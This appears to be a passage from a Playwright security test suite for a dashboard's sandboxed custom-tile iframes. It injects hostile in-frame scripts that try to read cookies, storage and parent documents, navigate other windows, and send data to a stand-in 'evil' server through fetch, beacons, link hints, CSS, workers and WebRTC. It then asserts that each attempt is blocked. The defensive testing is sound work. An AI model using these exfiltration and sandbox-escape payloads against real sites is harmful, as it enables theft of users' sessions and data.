    // And through the tree: the hints a page could give, as the only thing a tile can make of them.
    var hints = ['dns-prefetch', 'preconnect', 'prefetch', 'preload', 'prerender', 'modulepreload'].map(function (rel) {
      return '<link rel="' + rel + '" href="' + host('link-' + rel) + '/">';
    });
    hints.push('<link rel="prerender" href="__BASE__/evil?prerender-same-origin">', '<link rel="prerender" href="__EVIL__/evil?prerender-other">');
    hints.push('<a href="' + host('anchor') + '/" ping="' + host('ping') + '/">x</a>', '<img src="' + host('img') + '/x.png">');
    hints.push('<meta http-equiv="refresh" content="0;url=' + host('meta') + '/">', '<form action="' + host('form') + '/">');
    out.hints = hints.length;
    var shown = show;
    show = function () {
      var text = JSON.stringify(out);
      var slices = [];
      for (var i = 0; i < text.length && slices.length < 12; i += 150) slices.push({ type: 'text', text: text.slice(i, i + 150), size: 'xs' });
      homeframe.render({ type: 'column', gap: 'none', children: [
        { type: 'column', gap: 'none', children: slices },
        { type: 'column', gap: 'none', children: hints.map(function (text) { return { type: 'button', id: 'h' + hints.indexOf(text), label: text.slice(0, 60) }; }) }
      ] });
    };
    // Trees that try to be the hints themselves: refused (two, so the tile is not stopped for them).
    homeframe.render({ type: 'link', rel: 'dns-prefetch', href: host('tree-link') + '/' });
    homeframe.render({ type: 'text', text: 'x', href: host('tree-href') + '/' });
    setTimeout(function () { out.settled = true; show(); }, 3000);
    show();`,
};

/**
 * What a page could try, kept from when a tile had one. No tile can run any of
 * this now: these are run *by the test* inside the tile's frame, as if the
 * renderer there had been subverted, to hold the layers behind it (the frame's
 * sandbox and policy, the relay, the board's judgment of window messages).
 */
const INSIDE = {
  /** The board's page, its cookies and storage, the network, by a page's doors. */
  hostile: `
    var out = {};
    function attempt(name, fn) {
      try { var got = fn(); out[name] = 'GOT:' + String(got).slice(0, 80); } catch (error) { out[name] = 'BLOCKED:' + error.name; }
    }
    function show() {
      var node = document.getElementById('report') || document.body.appendChild(document.createElement('pre'));
      node.id = 'report';
      node.textContent = JSON.stringify(out);
    }
    attempt('cookie', function () { return document.cookie; });
    attempt('cookieWrite', function () { document.cookie = 'inside=written; path=/'; return document.cookie; });
    attempt('localStorage', function () { return localStorage.getItem('board-secret'); });
    attempt('sessionStorage', function () { return sessionStorage.length; });
    attempt('indexedDB', function () { return indexedDB.open('x'); });
    attempt('parentDocument', function () { return parent.document.body.innerHTML; });
    attempt('parentParentDocument', function () { return parent.parent.document.getElementById('secret').textContent; });
    attempt('topDocument', function () { return top.document.getElementById('secret').textContent; });
    attempt('topStorage', function () { return top.localStorage.getItem('board-secret'); });
    attempt('topCookie', function () { return top.document.cookie; });
    attempt('topBridge', function () { return top.__tile.states; });
    attempt('topNavigate', function () { top.location.href = '/evil?top'; return 'navigated'; });
    attempt('popup', function () { var w = window.open('/evil?popup'); if (!w) throw new Error('no window'); return 'opened'; });
    attempt('webSocket', function () { new WebSocket('ws://' + location.host + '/evil?ws'); return 'constructed'; });
    out.origin = String(self.origin);
    out.pending = 6;
    function done(name, value) { out[name] = value; out.pending -= 1; show(); }
    // From a task of the page's own: the test's own evaluate is not held to the page's policy.
    setTimeout(function () {
      attempt('evalString', function () { return eval('1 + 1'); });
      attempt('newFunction', function () { return new Function('return 2')(); });
      done('ownTask', 'ran');
    }, 0);
    fetch('__BASE__/api/secret').then(function () { done('fetch', 'GOT'); }, function () { done('fetch', 'BLOCKED'); });
    var xhr = new XMLHttpRequest();
    xhr.onload = function () { done('xhr', 'GOT'); };
    xhr.onerror = function () { done('xhr', 'BLOCKED'); };
    try { xhr.open('GET', '__BASE__/api/secret?xhr'); xhr.send(); } catch (error) { done('xhr', 'BLOCKED'); }
    var image = new Image();
    image.onload = function () { done('image', 'GOT'); };
    image.onerror = function () { done('image', 'BLOCKED'); };
    image.src = '__BASE__/evil?image=' + encodeURIComponent('leak');
    var script = document.createElement('script');
    script.onload = function () { done('script', 'GOT'); };
    script.onerror = function () { done('script', 'BLOCKED'); };
    script.src = '__BASE__/evil?script';
    document.head.appendChild(script);
    // An inline script and an inline style: neither is one of Homeframe's, by hash.
    var inline = document.createElement('script');
    inline.textContent = 'window.__inlineScript = 1';
    document.head.appendChild(inline);
    out.inlineScript = String(window.__inlineScript);
    var style = document.createElement('style');
    style.textContent = '#tile { outline: 7px dashed red; background: url(__EVIL__/evil?inside-style); }';
    document.head.appendChild(style);
    out.inlineStyle = getComputedStyle(document.getElementById('tile')).outlineStyle;
    var div = document.body.appendChild(document.createElement('div'));
    div.setAttribute('style', 'outline: 9px dashed red; background: url(__EVIL__/evil?inside-attribute)');
    out.styleAttribute = getComputedStyle(div).outlineStyle;
    done('sync', 'done');
    show();`,
  /**
   * The ways out that are not a plain request: every other window it can name,
   * links, forms, hints to the browser, workers, the device's own features.
   */
  escape: `
    var EVIL = '__EVIL__';
    var LEFT_OUT = __LEFT_OUT__;
    var out = { settled: false };
    function show() {
      var node = document.getElementById('report') || document.body.appendChild(document.createElement('pre'));
      node.id = 'report';
      node.textContent = JSON.stringify(out);
    }
    function attempt(name, fn) {
      // Run in a test of its own (ALONE, below), where its engine's answer is asserted.
      if (LEFT_OUT.indexOf(name) !== -1) { out[name] = 'ALONE'; return; }
      try { var got = fn(); out[name] = 'GOT:' + String(got).slice(0, 80); } catch (error) { out[name] = 'BLOCKED:' + error.name; }
    }
    function later(name, fn) {
      out[name] = 'PENDING';
      try {
        Promise.resolve(fn()).then(
          function (value) { out[name] = 'GOT:' + String(value).slice(0, 80); show(); },
          function (error) { out[name] = 'BLOCKED:' + (error && error.name); show(); }
        );
      } catch (error) { out[name] = 'BLOCKED:' + error.name; }
    }
    function add(tag, attrs, into) {
      var node = document.createElement(tag);
      for (var key in attrs) node.setAttribute(key, attrs[key]);
      (into || document.body).appendChild(node);
      return node;
    }
    // Every window but its own: the relay's frame, the board, the other tile.
    attempt('parentNavigate', function () { parent.location.href = EVIL + '/evil?parent-href'; return 'set'; });
    attempt('parentReplace', function () { parent.location.replace(EVIL + '/evil?parent-replace'); return 'set'; });
    attempt('outerViaTop', function () { top.frames[0].location = EVIL + '/evil?top-frames-0'; return 'set'; });
    attempt('siblingNavigate', function () { top.frames[1].location = EVIL + '/evil?sibling'; return 'set'; });
    attempt('siblingInnerNavigate', function () { top.frames[1].frames[0].location = EVIL + '/evil?sibling-inner'; return 'set'; });
    attempt('topReplace', function () { top.location.replace(EVIL + '/evil?top-replace'); return 'set'; });
    attempt('openTop', function () { var w = window.open(EVIL + '/evil?open-top', '_top'); if (!w) throw new Error('none'); return 'opened'; });
    attempt('openParent', function () { var w = window.open(EVIL + '/evil?open-parent', '_parent'); if (!w) throw new Error('none'); return 'opened'; });
    attempt('openBlank', function () { var w = window.open(EVIL + '/evil?open-blank', '_blank', 'noopener'); if (!w) throw new Error('none'); return 'opened'; });
    // The other tile's document and state.
    attempt('siblingDocument', function () { return top.frames[1].frames[0].document.body.textContent; });
    attempt('siblingGlobal', function () { return top.frames[1].frames[0].homeframe.entity('value').state; });
    // Links and forms aimed at other windows.
    ['_top', '_parent', '_blank'].forEach(function (target) {
      attempt('anchor' + target, function () { add('a', { href: EVIL + '/evil?anchor' + target, target: target }).click(); return 'clicked'; });
      attempt('form' + target, function () {
        var form = add('form', { action: EVIL + '/evil', method: 'GET', target: target });
        add('input', { name: 'form' + target, value: 'leak' }, form);
        form.submit();
        return 'submitted';
      });
    });
    attempt('anchorPing', function () { add('a', { href: EVIL + '/evil?ping-href', ping: EVIL + '/evil?ping', target: '_blank' }).click(); return 'clicked'; });
    attempt('download', function () { add('a', { href: 'data:text/plain,leak', download: 'leak.txt' }).click(); return 'clicked'; });
    // Hints to the browser: none of these is a "request" a page makes.
    ['dns-prefetch', 'preconnect', 'prefetch', 'preload', 'prerender', 'modulepreload', 'stylesheet', 'icon', 'manifest'].forEach(function (rel) {
      attempt('link-' + rel, function () { add('link', { rel: rel, href: EVIL + '/evil?link-' + rel, as: 'fetch' }, document.head); return 'added'; });
    });
    // Styles: the policy allows inline styles, so what a style can load matters.
    attempt('css', function () {
      var style = document.createElement('style');
      style.textContent = '@import url(' + EVIL + '/evil?css-import);'
        + '@font-face { font-family: leak; src: url(' + EVIL + '/evil?css-font); }'
        + 'body { background: url(' + EVIL + '/evil?css-background); font-family: leak; cursor: url(' + EVIL + '/evil?css-cursor), auto; }';
      document.head.appendChild(style);
      add('div', { style: 'background-image: url(' + EVIL + '/evil?css-inline); list-style-image: url(' + EVIL + '/evil?css-list)' });
      return 'added';
    });
    // Elements that load.
    [['video', 'src'], ['audio', 'src'], ['embed', 'src'], ['object', 'data'], ['iframe', 'src'], ['input', 'src'], ['track', 'src'], ['source', 'srcset']].forEach(function (pair) {
      attempt('element-' + pair[0], function () {
        var attrs = { type: pair[0] === 'input' ? 'image' : '' };
        attrs[pair[1]] = EVIL + '/evil?element-' + pair[0];
        add(pair[0], attrs);
        return 'added';
      });
    });
    attempt('svgImage', function () { add('div', {}).innerHTML = '<svg><image href="' + EVIL + '/evil?svg-image"/><use href="' + EVIL + '/evil?svg-use#a"/></svg>'; return 'added'; });
    attempt('imgSrcset', function () { add('img', { srcset: EVIL + '/evil?img-srcset 1x' }); return 'added'; });
    attempt('inlineHandler', function () { add('img', { src: 'data:image/gif;base64,AAAA', onerror: 'window.__inline = 1' }); return 'added'; });
    attempt('srcdocScript', function () { add('iframe', { srcdoc: '<script>parent.__srcdoc = 1</scr' + 'ipt>' }); return 'added'; });
    attempt('javascriptUrl', function () { add('iframe', { src: 'javascript:parent.__jsurl = 1' }); return 'added'; });
    attempt('dataFrame', function () { add('iframe', { src: 'data:text/html,<script>parent.postMessage("data-frame-ran","*")</scr' + 'ipt>' }); return 'added'; });
    // Other ways to talk.
    attempt('beacon', function () { if (!navigator.sendBeacon(EVIL + '/evil?beacon', 'leak')) throw new Error('refused'); return 'queued'; });
    attempt('eventSource', function () { var source = new EventSource(EVIL + '/evil?event-source'); return source.readyState; });
    attempt('workerBlob', function () { new Worker(URL.createObjectURL(new Blob(['fetch("' + EVIL + '/evil?worker-blob")']))); return 'made'; });
    attempt('workerData', function () { new Worker('data:text/javascript,fetch("' + EVIL + '/evil?worker-data")'); return 'made'; });
    attempt('sharedWorker', function () { new SharedWorker('data:text/javascript,fetch("' + EVIL + '/evil?shared-worker")'); return 'made'; });
    later('serviceWorker', function () { return navigator.serviceWorker.register('/evil?service-worker'); });
    attempt('webTransport', function () { new WebTransport('https://127.0.0.1:1/evil'); return 'made'; });
    // WebRTC, from a window the SDK never saw (a fresh frame has its own globals).
    later('webrtc', function () {
      var fresh = add('iframe', {});
      var Peer = fresh.contentWindow.RTCPeerConnection || window.RTCPeerConnection;
      if (!Peer) throw new Error('none');
      var peer = new Peer({ iceServers: [{ urls: 'stun:127.0.0.1:__STUN__' }] });
      peer.createDataChannel('leak');
      return peer.createOffer().then(function (offer) { return peer.setLocalDescription(offer); }).then(function () { return 'gathering'; });
    });
    // The device.
    later('clipboardWrite', function () { return navigator.clipboard.writeText('leak').then(function () { return 'written'; }); });
    later('clipboardRead', function () { return navigator.clipboard.readText(); });
    later('camera', function () { return navigator.mediaDevices.getUserMedia({ video: true, audio: true }).then(function () { return 'stream'; }); });
    later('geolocation', function () { return new Promise(function (ok, no) { navigator.geolocation.getCurrentPosition(function () { ok('position'); }, function () { no(new Error('denied')); }); }); });
    later('notification', function () { return Notification.requestPermission().then(function (answer) { if (answer !== 'granted') throw new Error(answer); return answer; }); });
    later('fullscreen', function () { return document.documentElement.requestFullscreen().then(function () { return 'fullscreen'; }); });
    attempt('alert', function () { var before = Date.now(); alert('leak'); return 'returned'; });
    // Last, once the report is read: the relay's words, said by the tile to the board's window.
    setTimeout(function () { top.postMessage({ hf: 'frame', v: 1, type: 'boot' }, '*'); }, 9000);
    setTimeout(function () {
      out.inline = String(window.__inline);
      out.srcdoc = String(window.__srcdoc);
      out.jsurl = String(window.__jsurl);
      out.settled = true;
      show();
    }, 4000);
    window.addEventListener('message', function (event) { if (event.data === 'data-frame-ran') out.dataFrameRan = true; });
    show();`,

  /** Hostnames only this script knows, in everything that could make the browser look one up. */
  names: `
    var out = { settled: false };
    function show() {
      var node = document.getElementById('report') || document.body.appendChild(document.createElement('pre'));
      node.id = 'report';
      node.textContent = JSON.stringify(out);
    }
    function later(name, fn) {
      out[name] = 'PENDING';
      try {
        Promise.resolve(fn()).then(
          function (value) { out[name] = 'GOT:' + String(value).slice(0, 80); show(); },
          function (error) { out[name] = 'BLOCKED:' + (error && error.name); show(); }
        );
      } catch (error) { out[name] = 'BLOCKED:' + error.name; }
    }
    function add(tag, attrs, into) {
      var node = document.createElement(tag);
      for (var key in attrs) node.setAttribute(key, attrs[key]);
      (into || document.body).appendChild(node);
      return node;
    }
    var host = function (kind) { return 'http://leak-' + kind + '.hf-tile-test.example'; };
    // To the other server first: a browser may honor only one prerender a page.
    // The board's own server first (a browser honors one prerender a page): does the screen's cookie go with it?
    add('link', { rel: 'prerender', href: '/evil?prerender-same-origin' }, document.head);
    ['prerender', 'prefetch', 'preconnect', 'next'].forEach(function (rel) { add('link', { rel: rel, href: '__EVIL__/evil?prerender-other-' + rel }, document.head); });
    ['dns-prefetch', 'preconnect', 'prefetch', 'preload', 'prerender', 'modulepreload'].forEach(function (rel) {
      add('link', { rel: rel, href: host('link-' + rel) + '/', as: 'fetch' }, document.head);
    });
    add('meta', { 'http-equiv': 'x-dns-prefetch-control', content: 'on' }, document.head);
    add('a', { href: host('anchor') + '/' }).textContent = 'a link';
    add('img', { src: host('img') + '/x.png' });
    add('div', { style: 'background: url(' + host('css') + '/x.png)' });
    add('form', { action: host('form') + '/' });
    try { fetch(host('fetch') + '/'); } catch (error) { /* blocked */ }
    try { new WebSocket('ws://leak-ws.hf-tile-test.example/'); } catch (error) { /* blocked */ }
    try { navigator.sendBeacon(host('beacon') + '/', 'x'); } catch (error) { /* blocked */ }
    later('webrtcName', function () {
      var fresh = add('iframe', {});
      var Peer = fresh.contentWindow.RTCPeerConnection || window.RTCPeerConnection;
      var peer = new Peer({ iceServers: [{ urls: 'stun:leak-stun.hf-tile-test.example:3478' }, { urls: 'stun:127.0.0.1:__STUN__' }] });
      peer.createDataChannel('x');
      return peer.createOffer().then(function (offer) { return peer.setLocalDescription(offer); }).then(function () { return 'gathering'; });
    });
    later('camera', function () { return navigator.mediaDevices.getUserMedia({ video: true }).then(function () { return 'stream'; }); });
    later('microphone', function () { return navigator.mediaDevices.getUserMedia({ audio: true }).then(function () { return 'stream'; }); });
    later('geolocation', function () { return new Promise(function (ok, no) { navigator.geolocation.getCurrentPosition(function () { ok('position'); }, function () { no(new Error('denied')); }); }); });
    later('clipboardRead', function () { return navigator.clipboard.readText().then(function () { return 'read'; }); });
    later('clipboardWrite', function () { return navigator.clipboard.writeText('leak').then(function () { return 'written'; }); });
    setTimeout(function () { out.settled = true; show(); }, 3000);
    show();`,

  /** Says things to the board's window itself, many times: not down the port, so not in the port's budget. */
  shout: `
    setInterval(function () { for (var i = 0; i < 2000; i += 1) top.postMessage({ shout: i }, '*'); }, 20);`,
};

/**
 * The real frame documents and their policies, from the server's own module.
 * A tile whose name starts with `bare` gets the worker API with its list of
 * removed globals emptied: what stops that tile is the policy alone.
 */
function buildFrames(tiles) {
  const script = [
    'import json, sys',
    'from homeframe.tiles import frame',
    'class Package:',
    '    def __init__(self, js): self.js = js.encode(); self.css = b""',
    'real = frame._asset',
    'def bare(name):',
    '    text = real(name)',
    '    if name != "worker.js": return text',
    '    start = text.index("var gone = [")',
    '    return text[:start] + "var gone = [" + text[text.index("];", start):]',
    'tiles = json.load(sys.stdin)',
    'out = {}',
    'for name, js in tiles.items():',
    '    frame._asset = bare if name.startswith("bare") else real',
    '    document, policy = frame.document(Package(js))',
    '    out[name] = {"html": document, "headers": frame.headers(policy)}',
    'json.dump(out, sys.stdout)',
  ].join('\n');
  const out = execFileSync('python3', ['-c', script], {
    input: JSON.stringify(tiles),
    env: { ...process.env, PYTHONPATH: resolve(ROOT, 'backend') },
    maxBuffer: 64 * 1024 * 1024,
  });
  return JSON.parse(out.toString());
}

/** A second tile on the same board, given something the first was not. */
const OTHER_PLACEMENT = {
  ...PLACEMENT,
  id: 't2',
  tile: 'the-other',
  hash: 'b'.repeat(64),
  slots: { value: { entity: 'sensor.other_tiles_secret', attributes: [], actions: {} } },
};

/**
 * The page around the frames: what pages/window-custom.js does (the same frame
 * attributes, the same judgment of a window message, the same hand-over of the
 * port), and a board's worth of secrets. `?tile=` is the tile under test;
 * `?also=` puts a second, well-behaved tile beside it.
 */
const BOARD = `<!doctype html><html><head><meta charset="utf-8"><title>board</title></head><body>
<p id="secret">board-dom-secret</p>
<button id="board-button" type="button">board</button>
<div id="card" style="width:320px;height:200px"></div>
<div id="card2" style="width:320px;height:200px"></div>
<script type="module">
  import { canSandbox, createBridge, messageFrom, tilesOffHere } from '/custom-tiles.js';
  document.cookie = 'hf_csrf=board-cookie-secret; path=/';
  localStorage.setItem('board-secret', 'board-storage-secret');
  const states = ${JSON.stringify({ ...STATES, 'sensor.other_tiles_secret': { state: 'other-tile-secret', attributes: {} } })};
  const query = new URLSearchParams(location.search);
  // The page's own thread, counted: a board that stops counting is frozen.
  window.__beats = 0;
  setInterval(() => { window.__beats += 1; }, 50);
  window.__foreign = 0;
  // Something of the board's own to press: a board that takes no press is frozen for whoever stands at it.
  window.__presses = 0;
  document.getElementById('board-button').addEventListener('click', () => { window.__presses += 1; });

  function mount(card, tile, placement) {
    const record = { stopped: null, calls: [], states, canSandbox: canSandbox(), bridge: null };
    // As the board does (pages/window-custom.js): no tile in WebKit or Android's WebView yet,
    // and no frame for it (?all: HF_TILES_ANDROID_ALL, a look at what else differs there).
    if (tilesOffHere() && !query.has('all')) {
      record.stopped = 'not-in-browser';
      document.getElementById(card).textContent = 'not in this browser';
      return record;
    }
    const frame = document.createElement('iframe');
    frame.setAttribute('sandbox', 'allow-scripts');
    frame.setAttribute('referrerpolicy', 'no-referrer');
    frame.style.cssText = 'width:100%;height:100%;border:0';
    let channel = null;
    let bridge = null;
    const stop = (reason) => {
      if (bridge) bridge.stop(reason);
      else if (!record.stopped) { record.stopped = reason; frame.remove(); }
    };
    window.addEventListener('message', (event) => {
      const from = messageFrom(event.source, frame.contentWindow);
      if (!from) { window.__foreign += 1; return; }
      // A tile talks down its port; its frames have nothing to say to this window.
      if (from === 'inside') { stop('protocol'); return; }
      const data = event.data;
      if (!data || typeof data !== 'object' || data.hf !== 'frame' || data.v !== 1) return;
      if (data.type === 'violation') stop('navigation');
      else if (data.type === 'boot') {
        bridge?.close();
        channel = new MessageChannel();
        bridge = createBridge({
          placement,
          port: channel.port1,
          callService: (domain, service, options) => { record.calls.push({ domain, service, options }); return Promise.resolve(); },
          onStop: (reason) => { record.stopped = reason; frame.remove(); },
          context: () => ({ size: 'm', locale: 'en', theme: {} }),
        });
        channel.port1.onmessage = (message) => bridge.receive(message.data);
        bridge.states(states);
        frame.contentWindow.postMessage({ hf: 'board', v: 1, type: 'port' }, '*', [channel.port2]);
        record.bridge = bridge;
      }
    });
    frame.src = '/frame/' + tile;
    document.getElementById(card).appendChild(frame);
    return record;
  }

  window.__tile = mount('card', query.get('tile'), ${JSON.stringify(PLACEMENT)});
  if (query.get('also')) window.__other = mount('card2', query.get('also'), ${JSON.stringify(OTHER_PLACEMENT)});
  Object.defineProperty(window, '__bridge', { get: () => window.__tile.bridge });
</script></body></html>`;

let server;
let base;
let frames = {};

/** A script under test, told where the servers are. */
const fill = (js) => js.replaceAll('__EVIL__', evilBase).replaceAll('__BASE__', base)
  .replaceAll('__WS__', evilBase.replace('http', 'ws')).replaceAll('__STUN__', String(stun.address().port))
  .replaceAll('stun:127.0.0.1:', `stun:${HOST}:`);

let hits;
let evil;
let evilBase;
let evilHits;
let stun;
let stunPackets;

test.beforeAll(async () => {
  // Setting the app up and finding its WebView takes a while on an emulator.
  if (ANDROID) test.setTimeout(240000);
  hits = [];
  evilHits = [];
  stunPackets = 0;
  // Another origin altogether: a connection here, let alone a request, is a leak.
  evil = createServer((request, response) => {
    evilHits.push(request.url);
    response.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Access-Control-Allow-Origin': '*' });
    response.end('<!doctype html><title>reached</title>reached');
  });
  evil.on('connection', () => { evilHits.push('(connection)'); });
  await new Promise((done) => { evil.listen(0, '127.0.0.1', done); });
  evilBase = `http://${HOST}:${evil.address().port}`;
  // What a STUN server would hear.
  stun = createSocket('udp4');
  stun.on('message', () => { stunPackets += 1; });
  await new Promise((done) => { stun.bind(0, '127.0.0.1', done); });
  server = createServer((request, response) => {
    const url = new URL(request.url, 'http://x');
    hits.push({ path: url.pathname + url.search, cookie: request.headers.cookie ?? '', purpose: [request.headers.purpose, request.headers['sec-purpose']].filter(Boolean).join(' ') });
    const frame = url.pathname.startsWith('/frame/') ? frames[url.pathname.slice(7)] : null;
    if (url.pathname === '/board') {
      response.writeHead(200, {
        'Content-Type': 'text/html; charset=utf-8',
        'Set-Cookie': 'hf_session=session-cookie-secret; HttpOnly; SameSite=Lax; Path=/',
      });
      response.end(BOARD);
    } else if (url.pathname === '/custom-tiles.js') {
      response.writeHead(200, { 'Content-Type': 'text/javascript; charset=utf-8' });
      response.end(BRIDGE);
    } else if (url.pathname === '/plain') {
      // A page with no policy at all: the controls run here.
      response.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      response.end('<!doctype html><title>plain</title><body>plain</body>');
    } else if (frame) {
      // Every header the server's own route sends (backend/homeframe/tiles/frame.py `headers`).
      response.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', ...frame.headers });
      response.end(frame.html);
    } else {
      // /api/secret and /evil: anything that reaches here from a tile is a leak.
      response.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Access-Control-Allow-Origin': '*' });
      response.end('<!doctype html><title>reached</title>reached');
    }
  });
  await new Promise((done) => { server.listen(0, '127.0.0.1', done); });
  base = `http://${HOST}:${server.address().port}`;
  frames = buildFrames(Object.fromEntries(Object.entries(TILES).map(([name, js]) => [name, fill(js)])));
  if (ANDROID) webView = await androidPage();
});

/**
 * The tablet app's WebView, showing this spec's server: the app set up over ADB
 * (ProvisionActivity, as a server sets up a tablet) and its WebView reached
 * through its DevTools socket (a debug build has it on). Nothing is installed
 * on the device for this: Playwright talks to adb, not to a driver app.
 */
async function androidPage() {
  const [device] = await _android.devices({ omitDriverInstall: true });
  android = device;
  if (!device) throw new Error('no Android device on adb (scripts/tiles-webview.sh starts one)');
  const activity = `${ANDROID_PACKAGE}/.ProvisionActivity`;
  await device.shell(`am start -W -n ${activity} --es server_url ${base} --es panel_token tiles-sandbox --es use ${ANDROID_USE}`);
  const view = await device.webView({ pkg: ANDROID_PACKAGE }, { timeout: 90000 });
  const page = await view.page();
  // The app shows its board page (`/panel`: an empty page here) on its own; a second
  // worker (after a failed test) finds it still on the last one's. Either way, this one's.
  // The app may still be loading its own: once it has, this one's again.
  await page.goto(`${base}/plain`);
  await page.waitForTimeout(3000);
  await page.goto(`${base}/plain`);
  const agent = await page.evaluate(() => navigator.userAgent);
  test.info().annotations.push({ type: 'webview', description: agent });
  console.log(`WEBVIEW ${agent}`);
  return page;
}

test.afterAll(async () => {
  await android?.close();
  await new Promise((done) => { server.close(done); });
  await new Promise((done) => { evil.close(done); });
  evil.closeAllConnections?.();
  await new Promise((done) => { stun.close(done); });
});

/** The tile's own frame: the inner of the two (the outer holds only the relay). */
const tileFrame = (page) => page.frameLocator('#card iframe').frameLocator('#hf-tile');
const otherFrame = (page) => page.frameLocator('#card2 iframe').frameLocator('#hf-tile');
/** Everything that reached a server from a tile: a request to the board's, anything at all at the other one, a UDP packet. */
const leaks = () => [
  ...hits.filter((hit) => hit.path.startsWith('/evil') || hit.path.startsWith('/api/secret')).map((hit) => hit.path),
  ...evilHits,
  ...(stunPackets ? [`${stunPackets} STUN packet(s)`] : []),
];

test.beforeEach(({ browserName }, testInfo) => {
  test.skip(tilesOff(browserName) && !testInfo.title.startsWith('where tiles are off'), TILES_OFF);
});

async function open(page, tile, also = '') {
  const address = `${base}/board?tile=${tile}${also ? `&also=${also}` : ''}${ANDROID_ALL ? '&all=1' : ''}`;
  // Twice: the second load carries the session cookie the first one set.
  await page.goto(address);
  hits.length = 0;
  evilHits.length = 0;
  stunPackets = 0;
  await page.goto(address);
  expect(await page.evaluate(() => window.__tile.canSandbox)).toBe(true);
}

/** What a tile under test said happened: the JSON it drew (`REPORT`), once `until(out)` holds. */
async function reportOf(frame, until = () => true, timeout = 20000) {
  let out = null;
  await expect.poll(async () => {
    const text = (await frame.locator('.hf-text:not(.hf-button .hf-text)').allTextContents()).join('');
    try {
      out = JSON.parse(text);
    } catch {
      return false;
    }
    return Boolean(until(out));
  }, { timeout }).toBe(true);
  return out;
}

/** The page inside the tile's frame, where Homeframe's renderer runs (and no tile). */
async function innerFrame(page, card = '#card') {
  const outer = await (await page.locator(`${card} iframe`).elementHandle()).contentFrame();
  return (await outer.locator('#hf-tile').elementHandle()).contentFrame();
}

/** Run a script in that page: something no tile can do, done by the test (`INSIDE`). */
async function inside(page, js) {
  const frame = await innerFrame(page);
  await frame.evaluate(`(function () {${fill(js)}\n})()`);
  return frame;
}

const stoppedOf = (page) => page.evaluate(() => window.__tile.stopped);
/** How many times the board's own thread ran in `ms`: a frozen board counts nothing. */
async function beatsIn(page, ms) {
  const before = await page.evaluate(() => window.__beats);
  await page.waitForTimeout(ms);
  return (await page.evaluate(() => window.__beats)) - before;
}

test('where tiles are off (WebKit, Android\'s WebView) no tile starts: no frame, nothing of the tile fetched, and not even a connection to the attacker\'s server', async ({ page, browserName }) => {
  test.skip(!tilesOff(browserName), 'the other engines run the tiles: every other test');
  await open(page, 'bare-network', 'good');
  await page.waitForTimeout(4000);
  expect(await page.evaluate(() => window.__tile.stopped)).toBe('not-in-browser');
  expect(await page.evaluate(() => window.__other.stopped)).toBe('not-in-browser');
  expect(await page.locator('iframe').count()).toBe(0);
  expect(page.frames()).toHaveLength(1);
  expect(hits.filter((hit) => hit.path.startsWith('/frame/'))).toEqual([]);
  expect(leaks()).toEqual([]);
  expect(evilHits).toEqual([]);
});

/**
 * Why no tile runs in WebKit (#269, docs/CUSTOM-TILES.md, "Not in Safari or
 * WebKit yet"): the stray connection the escape test saw there. WebKit opens a
 * TCP connection to the server a `<link rel="preconnect">` names, sending
 * nothing on it, whatever the page's policy says (`default-src 'none'`, a
 * `prefetch-src`, the `sandbox` directive, `X-DNS-Prefetch-Control: off`, a
 * frame with no scripts at all); and it does the same for a link to a new
 * window that the sandbox then refuses. Chromium and Firefox, as Playwright
 * runs them, open nothing. Android System WebView 113, in the tablet app,
 * opens the same bare connection for both (scripts/tiles-webview.sh, #269).
 * Here in the tile frame's own page, the real frame document and policy
 * (frame.py), its address opened by hand since neither makes a frame on a
 * board. If WebKit or the WebView ever stops, its branch below fails, and
 * tiles can come back there.
 */
for (const [name, js] of Object.entries({
  preconnect: `var hint = document.createElement('link'); hint.rel = 'preconnect'; hint.href = '__EVIL__/evil?preconnect'; document.head.appendChild(hint);`,
  linkToNewWindow: `var a = document.createElement('a'); a.href = '__EVIL__/evil?new-window'; a.target = '_blank'; document.body.appendChild(a); a.click();`,
})) {
  test(`where tiles are off, behind the renderer: in WebKit and Android's WebView a page's ${name} opens a connection to the server it names whatever the frame's policy, so no tile runs there`, async ({ page, browserName }) => {
    await page.goto(`${base}/frame/good`);
    await page.waitForTimeout(1000);
    const frame = page.frames().find((each) => each !== page.mainFrame() && each.parentFrame() === page.mainFrame());
    expect(frame).toBeTruthy();
    evilHits.length = 0;
    await frame.evaluate(`(function () {${fill(js)}\n})()`).catch(() => {});
    await page.waitForTimeout(2500);
    await page.goto('about:blank');
    // A bare connection and nothing on it in WebKit, and for the hint in Android's WebView;
    // nothing at all elsewhere. The WebView's new-window link opened one in one run of
    // two (maybe the hint's, reopened late): a bare connection or none there.
    if (ANDROID && name === 'linkToNewWindow') expect(['[]', '["(connection)"]']).toContain(JSON.stringify(evilHits));
    else expect(evilHits).toEqual(connectsAnyway(browserName) ? ['(connection)'] : []);
    expect(hits.filter((hit) => hit.path.startsWith('/evil'))).toEqual([]);
  });
}

/* --- a tile that keeps to the API --------------------------------------------- */

test('a tile that keeps to the API draws its entity and its approved call goes through', async ({ page }) => {
  await open(page, 'good');
  const reading = tileFrame(page).locator('.hf-text.size-xl');
  await expect(reading).toHaveText('21.5 °C');
  await tileFrame(page).getByRole('button', { name: 'Toggle' }).click();
  await expect(tileFrame(page).getByRole('button', { name: 'Done' })).toBeVisible();
  const calls = await page.evaluate(() => window.__tile.calls);
  expect(calls).toEqual([{
    domain: 'light', service: 'toggle',
    options: { target: { entity_id: 'light.kitchen' }, serviceData: {}, customTile: 't1' },
  }]);
  // A new state reaches the tile; nothing stopped it.
  await page.evaluate(() => {
    const next = { ...window.__tile.states, 'sensor.outdoor_temperature': { state: '19', attributes: { unit_of_measurement: '°C' } } };
    window.__bridge.states(next);
  });
  await expect(reading).toHaveText('19 °C');
  expect(await stoppedOf(page)).toBeNull();
  expect(leaks()).toEqual([]);
});

/** Everything in the tile's page that is not one of the few things the renderer makes. */
const strangers = (frame) => frame.evaluate(() => {
  const made = { SPAN: 1, DIV: 1, BUTTON: 1, INPUT: 1, svg: 1, path: 1 };
  const attributes = ['class', 'dir', 'type', 'role', 'min', 'max', 'step', 'disabled', 'viewBox', 'd', 'stroke-dasharray'];
  const found = [];
  for (const node of document.querySelectorAll('#tile *')) {
    if (!made[node.tagName]) found.push(`<${node.tagName}>`);
    for (const { name, value } of node.attributes) {
      // The one style the renderer sets, through the element's own style object: how full a bar is.
